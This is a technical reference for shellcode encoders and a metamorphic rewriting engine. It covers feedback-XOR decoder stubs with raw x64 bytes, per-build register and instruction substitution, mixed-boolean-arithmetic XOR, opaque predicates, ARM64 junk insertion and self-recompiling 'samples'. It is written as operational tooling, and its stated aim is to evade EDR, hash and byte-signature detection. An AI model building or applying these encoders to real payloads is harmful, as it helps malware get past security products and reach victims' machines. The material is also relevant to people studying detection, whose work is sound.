# Shellcode Encoders — ADFL, XorMeta, Morph, MBA-XOR

## Overview

| Encoder | Self-modifying | Output type | EDR signal |
|---|---|---|---|
| ADFL | Yes | W+X page required | Medium — decoder stub pattern |
| XorMeta | Yes (W+X) | W+X page required | Low — random registers |
| Morph | No | Directly RX-executable | Very low — no stub, no W+X |
| MBA-XOR | Optional | Decoded at runtime | Low — no XOR opcode pattern |

---

## 1. ADFL — Additive Feedback Loop XOR

Based on the Shikata Ga Nai idea: key is not static — it evolves via feedback.

### Encryption (build time — FORWARD order; this scheme is self-synchronizing, so encrypt == decrypt function)
```python
seed = KEY  # single random byte
ct = bytearray(len(pt))
for i in range(len(pt)):
    ct[i] = pt[i] ^ seed
    seed = (pt[i] + seed) % 256  # feedback: seed updates from plaintext
```
Running the loop in reverse breaks the roundtrip (the decoder's seed history is forward-accumulated).

### Decryption (runtime, forward order)
```python
seed = KEY
for i in range(len(ct)):
    pt[i] = ct[i] ^ seed
    seed   = (pt[i] + seed) % 256  # same update from recovered plaintext
```

### x64 Decoder Stub Bytes
```nasm
; ADFL decoder — RIP-relative, x64
    mov   bl, KEY             ; 2 bytes: B3 xx
    mov   rcx, LENGTH         ; 7 bytes: 48 C7 C1 xx xx xx xx
    lea   rsi, [rip + 13]     ; 7 bytes: 48 8D 35 0D 00 00 00  (payload at +29)
.loop:
    mov   al,  [rsi]          ; 2 bytes: 8A 06
    xor   al,  bl             ; 2 bytes: 32 C3
    mov   [rsi], al           ; 2 bytes: 88 06
    add   bl,  al             ; 2 bytes: 00 C3
    inc   rsi                 ; 3 bytes: 48 FF C6
    loop  .loop               ; 2 bytes: E2 F3
    ; encoded payload follows immediately
```

Stub size: 29 bytes. Poly-morph the stub before use to avoid byte-level detection.

---

## 2. XorMeta — Metamorphic Rolling-XOR

### Key properties
- Per-build random register assignment (decoder uses different regs each time)
- Instruction equivalence substitutions per build
- Variable-length key (multi-byte)
- Requires W+X for self-decryption

### Equivalence transformations (applied randomly per build)
```
INC rX          -> ADD rX, 1       / LEA rX, [rX+1]
DEC rX          -> SUB rX, 1       / ADD rX, -1
XOR rX, rX      -> SUB rX, rX      / MOV rX, 0  / AND rX, 0
MOV rX, imm     -> XOR rX,rX ; ADD rX, imm
TEST rX, rX     -> OR rX, rX       / CMP rX, 0
JZ  target      -> JE target        (alias — same encoding)
```

### Junk instruction insertion
Insert dead code that does not affect decoder registers:
```nasm
PUSH RAX ; POP RAX          (no flag effect — safe anywhere; PUSH/POP do not modify EFLAGS)
MOV R10, R10                (no-op)
LEA R11, [RSP]              (no flag effect, no useful side-effect)
```

---

## 3. Morph — RX-Compatible Instruction Rewriter

### Design contract
- **No decoder stub** — output is directly executable as RX
- **No W+X** — safe to place in non-writable memory
- Structural divergence defeats hash/byte pattern matching

### Transformation types

#### IMM decomposition
```nasm
; original
MOV RAX, 0x12345678
; substituted
XOR RAX, RAX
ADD RAX, 0x1234
SHL RAX, 16
OR  RAX, 0x5678
```

#### Equivalence swap
```nasm
; original
XOR RBX, RBX
; substituted
SUB RBX, RBX
```

#### Dead code insertion (register-safe variants)
```nasm
; insert before any use of R11 where R11 is not live
MOV R11, 0x539
IMUL R11, 2
SHR R11, 1          ; R11 still 0x539 (dead, overwritten before use)
```

### CALL-POP preservation rule
Morph **must not** insert instructions between a CALL and its matching POP.
The rewriter tracks `CALL .next; .next: POP reg` anchor pairs via relocation table.

Anchor detection algorithm: scan for `E8 xx xx xx xx` (CALL rel32, forward) whose target
byte is `58..5F` (POP reg8) or `REX 58..5F`. Everything from the CALL's return address
(byte immediately after the CALL opcode) to end of shellcode is the **anchored zone** —
junk insertion and size-changing transforms are suppressed there. Size-preserving
transforms (direction-bit swap, XOR↔SUB zeroing) are still applied in the anchored zone.

### Rewrite preconditions for raw blobs

Overlapping instructions, data in code (strings, constants) and jump tables embedded in `.text` make a linear-sweep
rewriter corrupt the blob. Decode along the control flow from the entry points (follow `Jcc`/`JMP`/`CALL`/`RET`), build
the branch-target set, and treat every undecodable range as data: no transform inside it and no size-changing transform
across an instruction whose bytes are also a branch target. Sites reached only through computed targets and self-modifying
code cannot be realigned without emulation; relocate them or leave them untouched.

---

### Full Transform Catalogue (ADE Morph engine)

#### A. IMM Decomposition — `morphImm()`

Targets: `MOV reg, imm64` (10 bytes, REX.W) and `MOV reg, imm32` (5 bytes).

Strategy — work **backwards** from target value, undo random ADD/SUB/XOR operations,
then emit the resulting chain forward:
```
original:  MOV RAX, 0xDEADBEEF
morphed:   PUSHFQ
           MOV RAX, <rand_seed>      ; computed starting value
           ADD RAX, <r1>             ; random imm32, sign-extended
           XOR RAX, <r2>
           SUB RAX, <r3>
           POPFQ
```

**Why PUSHFQ/POPFQ**: `MOV reg, imm` does NOT modify flags. `ADD`/`SUB`/`XOR` do.
Without the save/restore wrapper, code that depends on flags set before the original MOV
could observe changed flags after. PUSHFQ/POPFQ preserves the EFLAGS contract. Run a forward flag-liveness walk
first: where no flag reader precedes the next flag writer, emit the chain without the wrapper (see G).

Constraint: all random values are sign-extended imm32 (32-bit random → sign-extend to 64)
so every step encodes as `REX.W + 81 /r imm32` (7 bytes) without needing a 10-byte imm64.

Chain length: 3–5 ops for imm64; 2–4 ops for imm32. Chosen uniformly at random per call.

---

#### B. Equivalence Swap — `morphEquiv()`

| Pattern detected | Possible output (random) | Flag contract |
|---|---|---|
| `XOR r, r` (mod=11 self-XOR) | `XOR r, r` \| `SUB r, r` | ZF=1, CF=0, OF=0, SF=0, PF=1 — identical |
| `SUB r, r` (mod=11 self-SUB) | `XOR r, r` \| `SUB r, r` | same |
| `NOP` (0x90) | multi-byte NOP (2/3/4-byte) | no flag effect |

**INC/DEC are NOT swapped with ADD/SUB 1** — `INC`/`DEC` do NOT modify CF, but `ADD`/`SUB`
DO. Code like `INC ECX; ADC EAX, 0` relies on CF being unchanged across `INC`.

**`MOV r, 0` is NOT emitted as a zeroing equivalent** — `MOV` does not set flags;
code may rely on ZF/CF being set by the original `XOR r,r` or `SUB r,r`.

---

#### C. Direction-Bit Swap — `morphDirSwap()`

x86 encodes many register-register ALU ops in two ways: direction bit selects which
operand is destination. Toggling it + swapping `reg`↔`r/m` in ModRM + swapping `REX.R`↔`REX.B`
produces a **different byte sequence** for the same instruction.

Pairs (both directions):
```
ADD(01↔03)  OR(09↔0B)   ADC(11↔13)  SBB(19↔1B)
AND(21↔23)  SUB(29↔2B)  XOR(31↔33)  CMP(39↔3B)
MOV(89↔8B)
```
Only applied to `mod=11` (register-register) encodings; size-preserving.
`TEST (85)`: commutative — swap `reg`↔`r/m` in ModRM (`reg` field is read-only in TEST).

---

#### D. Junk Insertion — `morphJunk()`

**Only** Intel-recommended multi-byte NOP encodings are safe:

| Bytes | Encoding |
|---|---|
| 1 | `90` (NOP) |
| 2 | `66 90` |
| 3 | `0F 1F 00` |
| 4 | `0F 1F 40 00` |
| 5 | `0F 1F 44 00 00` |
| 7 | `0F 1F 80 00 00 00 00` |
| 9 | `66 0F 1F 84 00 00 00 00 00` |

**Why only NOPs**: In x86-64, ANY 32-bit register write (e.g. `XCHG r32,r32`, `LEA r32,[r32]`,
`MOV r32,r32`) zero-extends to 64 bits and **corrupts the upper 32 bits** of the register.
So-called "safe junk" dummy instructions that clobber registers are NOT safe in 64-bit mode.

Junk is suppressed at: (a) `CALL $+0` return-address targets, (b) anchored zone.

---

#### E. Jump Widening + Stabilization

When junk insertion shifts a short-jump target, the displacement may overflow rel8 (-128..+127).
The engine widens automatically:
- `JMP short (EB xx)` → `JMP near (E9 xx xx xx xx)` (2 bytes → 5 bytes)
- `Jcc short (70..7F)` → `Jcc near (0F 80..8F xx xx xx xx)` (2 bytes → 6 bytes)
- `LOOP/JCXZ` — not widenable; left as-is (displacement clamped)

After any widening, sizes change again and all offsets must be recomputed.
The engine runs up to **5 stabilization passes** until no new widenings occur.

---

#### F. Prolog / Epilog Dead Zones

The final output wraps the morphed core:
```
[JMP rel32]  [dead zone: 32–256 random bytes]  [morphed shellcode]  [dead trailer: 16–64 bytes]
```
- JMP skips the dead zone entirely — the zone is never executed
- Dead bytes are Intel multi-byte NOPs + `PUSH reg; POP reg` pairs and `MOV r,r` variants
- Epilog dead trailer appended after last instruction — never reached, changes trailing hash

#### G. Flag-Aware Static Transforms

Prefer transforms that need no `PUSHFQ`/`POPFQ` wrapper: the `pushf`/`popf` frame around an ALU op (`66 9C` … `66 9D`)
is itself a static signature; wrap only where a forward liveness walk shows the affected flags live across the site.

| Transform | Rewrite | Flags |
|---|---|---|
| Immediate partition | `add`/`sub r,imm` split into two operations | result, ZF, SF, PF preserved; CF and OF reflect the second operation only |
| Logical inverse | `sub r,imm` → `add r,-imm` | result, OF, SF, ZF, PF preserved; CF inverted (imm ≠ 0); AF undefined; imm `-2^31` has no `add r,imm32` form |
| Logical inverse | `xor r,k` → `not r; xor r,~k` | identical (`not` writes no flags) |
| De Morgan | `and r,k` → `not; or r,~k; not`; `or r,k` → `not; and r,~k; not` | SF, ZF, PF come from the intermediate op — valid only where they are dead |
| Shift split | `shl/shr/sal/sar r,N` → counts `a` and `N-a` | CF from the last shift; OF defined only for 1-bit counts; AF undefined for count > 1 |
| Rotate count | `rol/ror r,c`: count masked to 5 bits (`0x1F`) for 8-, 16- and 32-bit operands, 6 bits (`0x3F`) for 64-bit operands — `ror eax,0xA` ≡ `ror eax,0x4A`, `rol rcx,0x31` ≡ `rol rcx,0xB1` | CF and OF identical (same effective count; OF undefined for counts above 1) |
| Displacement mutation | `mov rax,[rbx+disp]` → `lea rcx,[rbx+disp]; mov rax,[rcx]`, or `add rbx,disp; mov rax,[rbx]; sub rbx,disp` | `lea`/`mov` form: none; `add`/`sub` form writes CF/OF/SF/ZF/PF (flags dead only); both displacements encode as sign-extended imm32 with net offset 0 |
| Register swap | `xchg a,t; <instr with t in place of a>; xchg a,t` | none; REX.W forms only; `t ≠ a` (`xchg r,r` is NOP) |
| Stack constant | `push imm64` → `mov r64,imm64; push r64`, or `push S; sub qword ptr [rsp],K` | `push imm` has no 64-bit form (`push imm32` is sign-extended); the `sub` fix-up sets flags |

--- — Mixed Boolean Arithmetic

### Core identity
```
a XOR b  =  (a + b) - 2*(a AND b)
```
Replaces XOR with add/subtract/and — breaks single-instruction pattern scanners.

### Extended form (with rotation layer)
```c
static inline uint8_t mba_xor(uint8_t a, uint8_t b) {
    return (uint8_t)((a + b) - 2*(a & b));
}

static inline uint8_t ror3(uint8_t v) {
    return (v >> 3) | (v << 5);
}

// decrypt byte i:
uint8_t key_idx = (uint8_t)(i & (KEY_LEN - 1));  // KEY_LEN must be power of 2
uint8_t pt = ror3(mba_xor(ct[i], key[key_idx]));
```

### MBA modulo trick (avoids `%` which compiles to DIV or visible pattern)
```c
// i % kl  where kl is a power of 2:
uint8_t idx = (uint8_t)(i & (kl - 1));
// if kl is not power-of-2, use: i - kl*(i/kl)  intentionally slower
```

### Assembly inline MBA-XOR (x64 NASM, byte-at-a-time)
```nasm
; inputs: AL = ciphertext byte, BL = key byte
; output: AL = plaintext byte (ror3 applied)
    movzx cx,  al
    movzx dx,  bl
    add   cx,  dx              ; cx = a + b
    and   al,  bl              ; al = a & b
    add   al,  al              ; al = 2*(a & b)
    sub   cl,  al              ; cl = (a+b) - 2*(a&b) = a^b
    ; ror3(cl):
    mov   al,  cl
    shr   al,  3               ; >> 3
    mov   ch,  cl
    shl   ch,  5               ; << 5
    or    al,  ch              ; al = ror3(result)
```

---

## 5. Extended Morphing Techniques

Taxonomy of metamorphic transforms beyond what ADE Morph currently implements.

A sample that recompiles itself needs two transform layers with separate rules: the native code and the
IR bytecode of the generator carried in the image. Write the generator in the source subset it compiles
so it ships as bytecode and is re-transformed every generation; a generator kept native, or a fixed IR,
is a static signature. Require the generator to compile itself before adding transforms.

---

### 5.1 Register Renaming

Replace all uses of a register with an unused register throughout a function.
Changes opcode bytes (e.g. `inc eax` vs `inc ebx` differ), defeating byte-level patterns.

Constraints: (a) no spill at call boundaries (ABI registers must match); (b) must trace
liveness across basic blocks to ensure the substituted register is free for the whole region;
(c) in 64-bit mode, any 32-bit write clears upper 32 bits — renaming within same-width class only.

---

### 5.2 Code Transposition (Instruction Reordering)

Reorder independent instructions within a basic block. Requires dependency analysis:
- Build a def-use DAG for the block
- Any topological sort of the DAG is a valid reordering
- Conditional jumps and memory stores must anchor the order at block boundaries

SGN (Shikata Ga Nai) uses this on the **decoder stub** itself: the stub is represented as
a dependency graph so initialization sub-steps that have no ordering constraint are shuffled
per build — producing a unique byte sequence without changing decoder semantics.

---

### 5.3 Opaque Predicates

Insert dead branches whose condition is always true or always false but is hard for a static
analyzer to resolve:
```nasm
; Opaque predicate: x*(x+1) always even → bit 0 always 0
    mov  eax, SOME_REG
    imul eax, eax
    test eax, 1
    jnz  never_taken        ; dead branch — never executes
    ; real code continues
never_taken:
    ; garbage bytes (never reached)
```
Used to insert unreachable code blocks that look real to pattern scanners.

---

### 5.4 Memory-Operand Immediate Extraction (breakdev technique)

For instructions like `CMP [mem+SIB], imm32`, extract the immediate into a temp register
via arithmetic chain, then use the register-form of the instruction:
```nasm
; original: CMP [EDX+ESI*4+0x50], -0x12
; morphed:
    PUSH EAX
    MOV  EAX, <seed>         ; computed starting value
    ADD  EAX, <r1>           ; chain undoes to -0x12
    XOR  EAX, <r2>
    SUB  EAX, <r3>
    CMP  [EDX+ESI*4+0x50], EAX   ; same semantics, opcode changed (imm → reg form)
    POP  EAX
```
Opcode re-encoding: `83 /7 imm8` → `38 /r` or `3B /r` (CMP with reg source).
Requires a scratch register that can be saved/restored around the site.

---

### 5.5 SMT-Based Equivalence ([m]allotROPism)

Feed instruction semantics to an SMT solver (e.g. Z3). The solver generates all sequences
that produce the same output state. Produces more diverse substitutions than a static table
but requires offline pre-computation per target ISA subset.

Limitation: solver must be protected from stack-relative addresses (RSP-based values are
non-constant across instances — any solution containing a hardcoded RSP value is invalid).

---

### 5.6 MetaPHOR-Style Substitution Table

Static table of ~94 semantically equivalent instruction sequences.
Engine walks instructions sequentially, matches against table rules, random-picks a variant.
Conditions must be checked before substitution (example: `INC → ADD 1` only valid if CF
is not depended upon by a downstream consumer — requires simple liveness analysis).

Common table entries for x86-64:

| Original | Substitute | Condition |
|---|---|---|
| `INC reg` | `ADD reg, 1` | CF not live after |
| `DEC reg` | `SUB reg, 1` | CF not live after |
| `MOV reg, 0` | `XOR reg, reg` | flags not live before |
| `MOV reg, imm` | `XOR reg,reg; ADD reg,imm` | flags not live before |
| `ADD reg, -N` | `SUB reg, N` | always |
| `TEST reg, reg` | `OR reg, reg` / `CMP reg, 0` | always |
| `PUSH reg; POP reg` | `NOP` (any length) | stack balance maintained |
| `JZ` | `JE` | always (same encoding) |

---

### 5.7 ARM64 Liveness-Driven Mutation

Register roles (AAPCS64 §6.1.1 Table 2): X0–X7 arguments/results, X16/X17 IP0/IP1, X18 platform register (reserved on Darwin), X19–X28 callee-saved, X29 FP, X30 LR; NZCV is undefined across a call.

```c
/* bit N = XN (0..30), bit 31 = NZCV. Junk targets = dead caller-saved registers only. */
uint32_t dead = ~live_out & 0x1FFFFFFFu   /* X0..X28: drops X29, X30, NZCV */
                & ~0x1FF80000u            /* X19..X28 callee-saved */
                & ~(1u << 18);            /* X18 platform register */
```
- SP is never a junk target. Flag-writing junk (`ADD`/`SUB`/`ORR` forms) only where bit 31 of `live_out` is clear.
- Use/def: `BL`/`BLR` use X0–X7 (BLR also Rn), def X0–X17, X30 and NZCV; `RET` uses X0–X7 and X30 (or Rn); `B.cond` uses NZCV only.
- Writeback loads/stores (`[Xn, #imm]!`, `[Xn], #imm`) use and def the base `Xn`; a load defs `Rt`, a store uses `Rt`; `LDP`/`STP` track `Rt` and `Rt2`.
- Undecoded, SIMD/FP, PAC and system instructions are barriers (`use = def = 0xFFFFFFFF`): no junk adjacent, never reordered across them (`PACIASP`/`AUTIASP` included).
- Inside a loop (any backward branch) a register live anywhere in the body is live throughout: exclude the union of all live sets in the loop.
- Alternate generations: expanding (insert junk) and one-for-one (size-preserving substitution) so per-build size drift stays bounded.

---

### 5.8 Multi-Generation Size Control

A transform pass re-applied to its own output (junk insertion, unfolded constants, dead code) grows the
image every generation. Wrap it in two cleanups: constant folding plus dead-code and NOP removal before
the pass — this alone strips the previous generation's junk — then the same cleanup after the pass, per
site with probability 0.5, so half the expanded sites survive as variability and the rest collapse back.
Size then oscillates in a band instead of growing each generation; log `.text` size per generation and
treat a monotonic trend as a missing pass.
